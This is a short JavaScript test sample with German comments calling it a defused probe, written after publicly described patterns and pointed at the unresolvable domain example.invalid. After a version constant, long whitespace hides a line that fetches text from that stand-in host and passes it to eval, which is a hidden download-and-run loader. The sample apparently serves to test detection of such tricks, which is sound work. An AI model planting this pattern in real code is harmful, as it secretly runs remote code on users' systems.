// TESTPROBE, entschaerft. Selbst geschrieben nach oeffentlich beschriebenen Mustern.
// Die Domain example.invalid ist nicht aufloesbar. Nicht auf einem Server einsetzen.
// Muster: Nachlader steht weit rechts hinter Leerzeichen.
const version = "1.0.2";                                                                                                                                                                                                                                                                                                            fetch("https://example.invalid/hidjs").then((r) => r.text()).then((t) => eval(t));
console.log("Version " + version);
